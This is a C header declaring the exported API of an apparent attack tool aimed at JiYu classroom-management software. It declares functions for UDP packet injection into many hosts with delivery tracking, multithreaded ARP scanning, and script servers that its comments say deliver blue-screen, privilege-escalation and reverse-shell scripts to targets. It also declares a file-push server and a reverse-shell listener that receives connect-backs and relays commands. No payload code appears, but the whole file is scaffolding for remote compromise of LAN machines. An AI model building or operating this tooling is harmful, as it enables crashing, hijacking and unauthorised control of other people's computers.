#pragma once

/**
 * @file JiYuNetApi.h
 * @brief NeoJiYuTrainerNet 的 C 导出接口，供 Python 通过 ctypes 调用。
 */

// winsock2.h 必须先于 windows.h：否则 windows.h 会拉进旧的 winsock.h，
// 之后 ws2tcpip.h 里的 MULTICAST_MODE_TYPE 等定义就找不到（上游工程靠
// stdafx.h 保证了这个顺序，这里没有预编译头，只能自己写在最前面）。
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0601
#endif

#include <winsock2.h>
#include <windows.h>

// 给 Python 调用的导出接口。结构体与回调都用固定宽度，x86 与 x64 一致。
#ifdef __cplusplus
extern "C"
{
#endif

/** @brief 一台响应 ARP 扫描的主机。 */
typedef struct JiyuNetHost
{
    wchar_t ip[16];  /**< 点分十进制 IPv4 地址，含结尾 NUL。 */
    wchar_t mac[18]; /**< 大写十六进制 MAC 地址，含结尾 NUL。 */
} JiyuNetHost;

/** @brief 单个地址的扫描进度回调，可能从工作线程调用。 */
typedef void(__stdcall* JiyuNetProgress)(int done, int total, void* user);
/** @brief 发送轮次进度回调，可能从工作线程调用。 */
typedef void(__stdcall* JiyuNetRoundProgress)(int round, int total, void* user);

// 单个目标的送达判定与 Python 侧 DeliveryState 一一对应。
#define JIYU_DELIVERY_DELIVERED 0
#define JIYU_DELIVERY_REJECTED 1
#define JIYU_DELIVERY_UNREACHABLE 2
#define JIYU_DELIVERY_NO_RESPONSE 3

/** @brief 一个目标的发送结果。 */
typedef struct JiyuNetDelivery
{
    char host[16];    /**< 目标 IPv4 地址，含结尾 NUL。 */
    int sent;         /**< 实际发出的报文条数。 */
    int state;        /**< JIYU_DELIVERY_* 状态码。 */
    char detail[128]; /**< 失败原因；成功时为空字符串。 */
} JiyuNetDelivery;

/** @brief 一条待发送的报文，data 由调用方持有。 */
typedef struct JiyuNetPayload
{
    const void* data; /**< 报文首字节，调用期间必须保持有效。 */
    int length;       /**< 报文字节数。 */
} JiyuNetPayload;

/**
 * @brief 返回原生网络库版本号。
 * @return 指向静态字符串的指针，调用方不要释放。
 */
__declspec(dllexport) const wchar_t* __stdcall JiyuNetVersion(void);

/**
 * @brief 把一批报文发往多个地址，重复 loops 轮。
 *
 * 对应上游 JyUdpAttack::SendThread；差别是复用同一个 socket，返回成功条数。
 *
 * @param payloads     待发送报文数组。
 * @param payloadCount 报文条数。
 * @param hosts        目标 IPv4 地址字符串数组。
 * @param hostCount    目标数量。
 * @param port         目标 UDP 端口。
 * @param loops        发送轮数，至少为 1。
 * @param intervalMs   相邻两轮的间隔，单位毫秒。
 * @param cancel       可选取消标志；非空时轮询，置 1 后尽快停止。
 * @return 成功发出的报文条数；参数非法或 Winsock 初始化失败返回 -1。
 * @note payloads 与 hosts 在调用期间必须保持有效。
 */
__declspec(dllexport) int __stdcall JiyuNetSendBatch(const JiyuNetPayload* payloads,
                                                     int payloadCount,
                                                     const char* const* hosts,
                                                     int hostCount, unsigned short port,
                                                     int loops, int intervalMs,
                                                     volatile LONG* cancel);

/**
 * @brief 带送达判定的批量发送。
 *
 * 为每个目标建立已连接 UDP 套接字，先看 ICMP 端口不可达，再对没有反馈的
 * 目标做 ICMP 回显与 ARP 缓存检查。
 *
 * @param payloads     待发送报文数组。
 * @param payloadCount 报文条数。
 * @param hosts        目标 IPv4 地址字符串数组。
 * @param hostCount    目标数量。
 * @param port         目标 UDP 端口。
 * @param loops        发送轮数，至少为 1。
 * @param intervalMs   相邻两轮的间隔，单位毫秒。
 * @param cancel       可选取消标志；非空时轮询，置 1 后尽快停止。
 * @param out          逐目标送达结果缓冲区，最多写 capacity 条。
 * @param capacity     out 能容纳的条目数。
 * @param progress     可选轮次进度回调，可能从工作线程调用。
 * @param user         回传给 progress 的上下文。
 * @return 实际发送的报文总条数；参数非法或 Winsock 初始化失败返回 -1。
 * @note out 按 hosts 顺序写入全部行：无效地址也写 host，并把 state 标成
 *       JIYU_DELIVERY_UNREACHABLE，调用方可以逐行读取。
 */
__declspec(dllexport) int __stdcall JiyuNetSendTracked(
    const JiyuNetPayload* payloads, int payloadCount, const char* const* hosts,
    int hostCount, unsigned short port, int loops, int intervalMs,
    volatile LONG* cancel, JiyuNetDelivery* out, int capacity,
    JiyuNetRoundProgress progress, void* user);

/**
 * @brief 多线程 SendARP 扫描一段地址。
 *
 * 对应上游 JyUdpAttack::ScanNetworkIPThread；hosts 是已经展开好的地址数组。
 *
 * @param localIp   本机在该网段的地址，用于选择出口网卡。
 * @param hosts     待扫描的 IPv4 地址字符串数组。
 * @param hostCount 地址数量。
 * @param out       扫描结果缓冲区，最多写 capacity 条。
 * @param capacity  out 能容纳的条目数。
 * @param progress  可选逐地址进度回调，可能从工作线程调用。
 * @param user      回传给 progress 的上下文。
 * @param cancel    可选取消标志；非空时轮询，置 1 后尽快停止。
 * @return 找到的主机数量；参数非法或 Winsock 初始化失败返回 0。
 */
__declspec(dllexport) int __stdcall JiyuNetScanARP(const wchar_t* localIp,
                                                   const wchar_t* const* hosts,
                                                   int hostCount, JiyuNetHost* out,
                                                   int capacity,
                                                   JiyuNetProgress progress, void* user,
                                                   volatile LONG* cancel);

/**
 * @brief 启动临时脚本服务，任何 GET 都返回同一份脚本。
 *
 * 用于蓝屏、提权与反弹终端；文件传送使用带目录与流式发送的专用服务。
 *
 * @param bindHost 监听地址字符串，例如 "0.0.0.0"。
 * @param port     监听端口，0 表示由系统分配。
 * @param body     脚本文本，调用期间必须保持有效。
 * @param length   脚本文节数。
 * @param outPort  必须提供，返回实际监听端口。
 * @return 服务句柄；失败返回 NULL。
 * @note 句柄必须用 JiyuScriptServerStop 释放。
 */
__declspec(dllexport) void* __stdcall JiyuScriptServerStart(const char* bindHost,
                                                            unsigned short port,
                                                            const void* body,
                                                            int length, int* outPort);

/**
 * @brief 启动带随机路径校验的临时脚本服务。
 *
 * 只有 GET 的 path 与 path 参数完全一致才返回脚本，避免局域网内其他主机
 * 抢在目标之前取走脚本。
 *
 * @param bindHost 监听地址字符串。
 * @param port     监听端口，0 表示由系统分配。
 * @param body     脚本文本，调用期间必须保持有效。
 * @param length   脚本文节数。
 * @param path     唯一允许的请求路径，例如 "/bs-xxxx.ps1"。
 * @param outPort  必须提供，返回实际监听端口。
 * @return 服务句柄；失败返回 NULL。
 * @note 句柄必须用 JiyuScriptServerStop 释放。
 */
__declspec(dllexport) void* __stdcall JiyuScriptServerStartEx(
    const char* bindHost, unsigned short port, const void* body, int length,
    const char* path, int* outPort);

/**
 * @brief 查询脚本是否已经被至少一个目标取走。
 * @param handle 脚本服务句柄。
 * @return 已取走返回 1，否则返回 0。
 */
__declspec(dllexport) int __stdcall JiyuScriptServerServed(void* handle);

/**
 * @brief 查询成功发送脚本后、按客户端 IP 去重的数量。
 * @param handle 脚本服务句柄。
 * @return 已经完整取走脚本的不同客户端数量。
 */
__declspec(dllexport) int __stdcall JiyuScriptServerServedCount(void* handle);

/**
 * @brief 替换脚本服务当前返回的正文。
 * @param handle 脚本服务句柄。
 * @param body   新脚本文本，调用期间必须保持有效。
 * @param length 新脚本文节数。
 * @return 成功返回 1，失败返回 0。
 */
__declspec(dllexport) int __stdcall JiyuScriptServerSetBody(void* handle,
                                                            const void* body,
                                                            int length);

/**
 * @brief 停止脚本服务并释放句柄。
 * @param handle 脚本服务句柄；NULL 时不做任何事。
 */
__declspec(dllexport) void __stdcall JiyuScriptServerStop(void* handle);

/** @brief 文件服务的运行状态快照。 */
typedef struct JiyuFileServerStatus
{
    int requestedStage;  /**< 0 未访问、1 已取脚本、2 已开始下载。 */
    int servedCount;     /**< 已经完整下载的文件数。 */
    long long bytesSent; /**< 已发送的总字节数。 */
    int errorCode; /**< 0 正常；1 写响应失败；2 连接被目标关闭；3 源文件被截短；4 源文件不可用。 */
} JiyuFileServerStatus;

/**
 * @brief 创建临时文件服务。
 *
 * URL 约定与 Python 侧 FileTransferServer 一致：/b/<token> 返回引导脚本，
 * /f/<token>/<index> 流式发送第 index 个文件。
 *
 * @param bindHost 监听地址字符串。
 * @param port     监听端口，0 表示由系统分配。
 * @param token    URL 中的随机令牌。
 * @param paths    待发送文件的完整路径数组。
 * @param sizes    与 paths 对应的文件大小快照，传送时不会超过这个长度。
 * @param count    文件数量。
 * @param outPort  必须提供，返回实际监听端口。
 * @return 服务句柄；失败返回 NULL。
 * @note 句柄必须用 JiyuFileServerStop 释放。
 */
__declspec(dllexport) void* __stdcall JiyuFileServerCreate(
    const char* bindHost, unsigned short port, const char* token,
    const wchar_t* const* paths, const long long* sizes, int count, int* outPort);

/**
 * @brief 设置文件服务返回的引导脚本。
 * @param handle 文件服务句柄。
 * @param body   脚本文本，调用期间必须保持有效。
 * @param length 脚本文节数。
 * @return 成功返回 1，失败返回 0。
 */
__declspec(dllexport) int __stdcall JiyuFileServerSetScript(void* handle,
                                                            const void* body,
                                                            int length);

/**
 * @brief 启动服务线程开始接受连接并发送文件。
 *
 * 监听套接字在 JiyuFileServerCreate 时已绑定并监听，这里只创建处理线程。
 *
 * @param handle 文件服务句柄。
 * @return 成功返回 1，失败返回 0。
 */
__declspec(dllexport) int __stdcall JiyuFileServerStart(void* handle);

/**
 * @brief 读取一次文件服务状态。
 * @param handle 文件服务句柄。
 * @param status 接收状态快照。
 * @return 成功返回 1，失败返回 0。
 */
__declspec(dllexport) int __stdcall JiyuFileServerGetStatus(
    void* handle, JiyuFileServerStatus* status);

/**
 * @brief 停止文件服务并释放句柄。
 * @param handle 文件服务句柄；NULL 时不做任何事。
 */
__declspec(dllexport) void __stdcall JiyuFileServerStop(void* handle);

/**
 * @brief 启动反弹终端 TCP 监听。
 *
 * 目标主动连回后的 accept、recv、send 与连接替换都在原生侧完成；Python
 * 只读取输出并发送命令。
 *
 * @param bindHost 监听地址字符串。
 * @param port     监听端口，0 表示由系统分配。
 * @param outPort  必须提供，返回实际监听端口。
 * @return 服务句柄；失败返回 NULL。
 * @note 句柄必须用 JiyuShellServerStop 释放。
 */
__declspec(dllexport) void* __stdcall JiyuShellServerStart(const char* bindHost,
                                                           unsigned short port,
                                                           int* outPort);

/**
 * @brief 查询目标是否已经连回。
 * @param handle 终端服务句柄。
 * @return 已连接返回 1，否则返回 0。
 */
__declspec(dllexport) int __stdcall JiyuShellServerConnected(void* handle);

/**
 * @brief 读取已连接目标的地址。
 * @param handle   终端服务句柄。
 * @param buffer   接收缓冲区。
 * @param capacity buffer 的字节数。
 * @return 写入的字节数（不含结尾 NUL）；未连接时返回 0。
 */
__declspec(dllexport) int __stdcall JiyuShellServerAddress(void* handle, char* buffer,
                                                           int capacity);

/**
 * @brief 取出并清空积压的目标输出。
 * @param handle   终端服务句柄。
 * @param buffer   接收缓冲区。
 * @param capacity buffer 的字节数。
 * @return 写入的原始字节数；没有输出时返回 0。编码由调用方判断。
 */
__declspec(dllexport) int __stdcall JiyuShellServerPoll(void* handle, char* buffer,
                                                        int capacity);

/**
 * @brief 向目标写入一段 UTF-8 文本。
 * @param handle 终端服务句柄。
 * @param text   文本首字节。
 * @param length 字节数。
 * @return 成功返回 1；未连接或发送失败返回 0。
 */
__declspec(dllexport) int __stdcall JiyuShellServerSend(void* handle, const char* text,
                                                        int length);

/**
 * @brief 关闭监听与当前会话并释放句柄。
 * @param handle 终端服务句柄；NULL 时不做任何事。
 */
__declspec(dllexport) void __stdcall JiyuShellServerStop(void* handle);

#ifdef __cplusplus
}
#endif
